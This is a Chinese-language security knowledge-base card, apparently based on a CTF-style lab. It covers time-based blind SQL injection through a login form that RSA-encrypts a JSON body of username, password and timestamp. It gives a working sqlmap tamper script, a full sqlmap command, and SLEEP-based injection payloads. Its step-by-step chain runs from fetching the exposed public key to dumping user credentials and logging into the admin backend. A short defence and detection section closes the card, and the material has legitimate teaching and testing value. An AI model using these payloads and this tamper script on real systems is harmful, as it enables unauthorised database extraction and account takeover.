---
id: web-generic-sqli-rsa-json-envelope-sqlmap-tamper-time-blind
title: 前端 RSA 加密 JSON 登录请求的 SQL 注入：复刻 username/password/ts 封装并写 sqlmap tamper，时间盲注拖库
type: scenario
domain: web
path: web/generic/sqli
technique: rsa-json-envelope-sqlmap-tamper-time-blind-sqli
tags:
- sqli
- time-based
- mysql
- mariadb
- rsa
- encrypted-param
- sqlmap
- tamper
- json
- login
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-25'
updated: '2026-12-25'
verification:
  verified_by: verifier-V1547
  verified_at: '2026-12-25T18:50:40+08:00'
  notes: 已对照原文与截图核对：JSON(username/password/ts)+RSA PKCS#1 v1.5+Base64 的 data 封装、robots/pem 公钥获取（private.pem 仅下载提示未截内容）、时间盲注 10ms/10.05s/6ms 对照、rsa_tamper 脚本与 sqlmap 命令、MariaDB 5.5.68 指纹与 root@localhost/is DBA 说明均与原文一致；原文未在本机复跑，审核同。与 RSA 单字段登录绕过卡/对称加密 tamper 卡为不同封装与利用链，关联区分正确。
url: /docs/web/generic/sqli/web-generic-sqli-rsa-json-envelope-sqlmap-tamper-time-blind/
draft: false
kb_aliases:
- RSA 加密 JSON 参数 SQL 注入
- 加密登录请求时间盲注
- sqlmap tamper RSA 加密
- 公钥加密 JSON 封装注入
- ts 时间戳 RSA 封装
- data 密文参数注入
---

## 一句话结论

登录页把 `{"username","password","ts"}` 组成 JSON、用前端 RSA 公钥（PKCS#1 v1.5）加密成 Base64 放入 `data` 字段提交；服务端解密后仍把 `username` 拼接进 SQL，存在时间盲注。攻击者用站点公钥复刻同样的 JSON+时间戳封装，并把它写进 sqlmap 的 `tamper` 脚本（每次把 payload 放进 `username`、补 `password` 与当前 `ts`、RSA 加密再 Base64），即可 `--technique=T` 拖出库名、表、Flag 与后台账号口令，再拿口令登录后台。

## 原理

- **前端加密只是传输层封装**：登录页 JS 把用户名、密码和秒级时间戳 `ts` 组成 JSON，用内置 RSA 公钥加密后写进隐藏字段 `data` 再 POST。服务端解密拿到明文 JSON 之后才拼 SQL——加密发生在拼接之前，不改变注入语义。
- **公钥可公开获得，攻击者可自行加密**：非对称加密只保证“没有私钥不能解密”，不保证“只有页面能加密”。公钥可取 `robots.txt`（`Disallow: pem/`）提示的 `/pem/public.pem`，也可从登录页 JS 提取；攻击者用同一公钥、同一填充加密任意 payload，服务端一样能解密。文中同目录的 `private.pem` 也能直接下载（原文只截到下载提示，未截内容与匹配验证，属附带的配置问题）。
- **复刻封装的结构要求**：解密后的 JSON 需要 `username`、`password`、`ts` 三个字段；`ts` 为秒级时间戳，需与靶机时钟接近。tamper 每次为 payload 生成新的 `ts`，是为了让封装合法，并非关闭或绕过服务端校验。
- **RSA 明文长度上限**：2048 位 RSA 用 PKCS#1 v1.5 时单次明文上限为 `k-11` = 245 字节，限制针对整个 UTF-8 JSON 而不只是 SQL 串（中文占多字节）。payload 过长会让加密失败或服务端报错，进而被误判为“注入条件为假”；tamper 应在超长时显式报错，不要悄悄删字段或回退成明文。
- **时间盲注 oracle**：页面无回显，用 `admin' AND IF(1=1,SLEEP(10),0)-- -` 让真条件等待约 10 秒、`IF(1=2,SLEEP(10),0)` 假条件约 6ms，以响应时间差判定条件真假；同样可用 `IF(LENGTH(DATABASE())=7,SLEEP(10),0)` 等布尔条件逐位推断库名、表名、数据。
- **tamper 机制**：sqlmap 的 `tamper(payload, **kwargs)` 对每个注入 payload 做变换并返回最终提交值；这里把 payload 塞进 JSON 的 `username` 字段、补密码和当前时间戳、用公钥加密后再 Base64，替换 `data` 参数的值（`--data="data=base" -p data`）。这样 sqlmap 的检测与利用流程都自动走加密封装。
- **原实验环境**：MariaDB 5.5.68（sqlmap 指纹 `MySQL >= 5.0.12 AND time-based blind (query SLEEP)`、`5.5.68-MariaDB`），`--time-sec=1 --threads=1`；输出 `current user: root@localhost`、`is DBA: True` 仅代表数据库账户权限，不等于拿到系统 root。

## 触发条件

- 登录/认证接口把 RSA 加密的 `data`（或同类字段）提交，服务端解密后把字段拼接进 SQL，且注入结果不直接回显（时间盲注可用）。
- 能拿到公钥（`/pem/public.pem`、前端 JS 硬编码、接口返回等），且公钥与服务端解密私钥配套。
- 能还原加密前的结构与参数：JSON 字段名（`username`/`password`/`ts`）、填充（PKCS#1 v1.5）、输出编码（Base64）、提交字段名（`data`）。
- 目标数据库支持 `IF`/`SLEEP`（MySQL/MariaDB 等）；响应可被准确计时。
- 每个 payload 的整个 JSON 不超过 RSA 单次明文上限（2048 位为 245 字节）；超长需缩短 payload 或改用其它注入形态。

## 利用步骤

1. 探测：访问 `/robots.txt` 看到 `Disallow: pem/`，再访问 `/pem/public.pem` 拿到 `BEGIN PUBLIC KEY` 的公钥（同目录 `private.pem` 也可下载，属配置缺陷）。
2. 读登录页 JS（如 `jsencrypt.min.js` 或内联脚本），确认明文 JSON 结构 `{"username":...,"password":...,"ts":<秒级时间戳>}`、RSA PKCS#1 v1.5、Base64 输出、表单字段 `data`。
3. 手工做真假条件对照（保持页面 JS 原样加密，只改 `username`）：
   - 基线普通用户名：一次请求约 10ms；
   - `admin' AND IF(1=1,SLEEP(10),0)-- -`：约 10.05s；
   - `admin' AND IF(1=2,SLEEP(10),0)-- -`：约 6ms；
   - 交替重复确认延迟随条件变化，排除网络抖动。
4. 写 sqlmap tamper 脚本（放 `/tmp/pem/rsa_tamper.py`，同目录放 `public.pem` 并建 `__init__.py`）：读公钥 → `json.dumps({"username": str(payload), "password": "x", "ts": int(time.time())})` → 超过 245 字节报错 → `PKCS1v15` 加密 → Base64 返回。
5. 用 sqlmap 驱动：
   `sqlmap -u "http://target:8080/login.php" --data="data=base" --method=POST -p data --tamper=/tmp/pem/rsa_tamper.py --technique=T --dbms=MySQL --batch --threads=1 --timeout=20 --time-sec=1 --no-cast --banner --current-db --current-user --hostname --is-dba`
   然后 `--dbs`、`-D <库名> --tables`、`--sql-query="SELECT username, password FROM <库名>.users"` 等读取数据。
6. 用读到的后台账号口令登录 `/login.php`，进入上传后台等后续入口（原实验下一段是上传竞态）。
7. 结果甄别：sqlmap 输出的 `resumed` 表示复用了历史会话，不能当作本轮全部重取；`root@localhost`/`is DBA True` 是数据库账号属性；响应耗时异常或加密报错先检查 JSON 字节长度。

## PoC

```python
# /tmp/pem/rsa_tamper.py（python3，需 cryptography；同目录放 public.pem 与 __init__.py）
import base64, json, time
from pathlib import Path
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import padding, rsa

PUB_PATH = Path(__file__).with_name("public.pem")
_PUB = serialization.load_pem_public_key(PUB_PATH.read_bytes())
_MAX = (_PUB.key_size + 7) // 8 - 11  # 2048 位 PKCS#1 v1.5 上限 245 字节

def tamper(payload, **kwargs):
    if payload is None:
        return payload
    data = json.dumps({"username": str(payload), "password": "x", "ts": int(time.time())},
                      ensure_ascii=False, separators=(",", ":")).encode("utf-8")
    if len(data) > _MAX:
        raise ValueError("RSA plaintext too long: %d bytes, max %d" % (len(data), _MAX))
    return base64.b64encode(_PUB.encrypt(data, padding.PKCS1v15())).decode("ascii")
```

```bash
sqlmap -u "http://target:8080/login.php" --data="data=base" --method=POST -p data \
  --tamper=/tmp/pem/rsa_tamper.py --technique=T --dbms=MySQL --batch --threads=1 \
  --timeout=20 --time-sec=1 --no-cast --banner --current-db --current-user --hostname --is-dba
```

手工真假条件（在登录页 JS 加密下提交的 `username`）：

```sql
admin' AND IF(1=1,SLEEP(10),0)-- -
admin' AND IF(1=2,SLEEP(10),0)-- -
admin' AND IF(LENGTH(DATABASE())=7,SLEEP(10),0)-- -
```

原文实测：真条件约 10.05s、假条件约 6ms，库名 `flag_db`（7 字节）；sqlmap 识别为 MariaDB 5.5.68 时间盲注并枚举出表与数据；随后用读到的 users 表管理员口令登录进入上传后台。未在本机复跑。

## 变体与关联

- [[web-generic-sqli-rsa-public-key-encrypted-password-login-bypass]]：同为“前端 RSA 加密登录参数 + 解密后拼接 SQL”，但该卡是“单字段密码加密 + 布尔比较查询登录绕过”；本卡是“JSON 多字段 + ts 时间戳封装 + 写 sqlmap tamper + 时间盲注拖库”，封装、payload 类型与利用流程不同。
- [[web-generic-sqli-aes-cbc-encrypted-param-sqlmap-custom-tamper]]、[[web-generic-sqli-sm4-ecb-all-params-encrypted-blind]]、[[web-generic-sqli-base64-encoded-param-tamper]]：对称加密/编码参数 + tamper 的同类家族；本卡为非对称公钥 + JSON+ts 封装。
- 变体：填充可能是 OAEP 或 PKCS#1 v1.5，按前端实现对齐；RSA 位数更小（1024）时上限更小（117 字节）；`ts` 若被服务端做时效性/签名校验，需保持时钟接近或先找签名密钥；无时间盲注回显时可换布尔/报错盲注并配 tamper 同理使用。
- 边界：服务端若对解密后的输入做参数化/转义、或登录走哈希本地比对，则无注入；前端 JS 的“WAF”过滤可被直接调用加密逻辑绕过；payload 超长导致加密失败时应先检查 JSON 长度，不要误判为注入不成立。

## 检测与防御

- **根治**：SQL 全部参数化/预编译，解密后的字段当普通数据绑定；登录改为“查询用户哈希后本地校验”。
- **密钥与目录**：私钥文件绝不能放在 Web 可访问目录（`pem/` 不应可下载），公钥也无需通过可列举目录暴露；robots.txt 不提示敏感路径。
- **服务端检测**：登录接口按 IP/账号限速与失败锁定；对响应耗时异常长（如数秒到十秒级）的登录请求告警；开启数据库慢查询/审计，关注 `SLEEP` 等延时函数；在解密之后做输入校验（解密网关/SDK 需能看到明文 payload）。
- **日志线索**：同一来源对登录接口的高频、加密密文长度异常/固定或反复重放；sqlmap 类 UA 或请求节奏。
- **认知**：前端加密只能提高抓包阅读成本，不能防重放与注入；看到 `data` 密文参数不要停在加密层，应按解密后的数据流继续测注入。
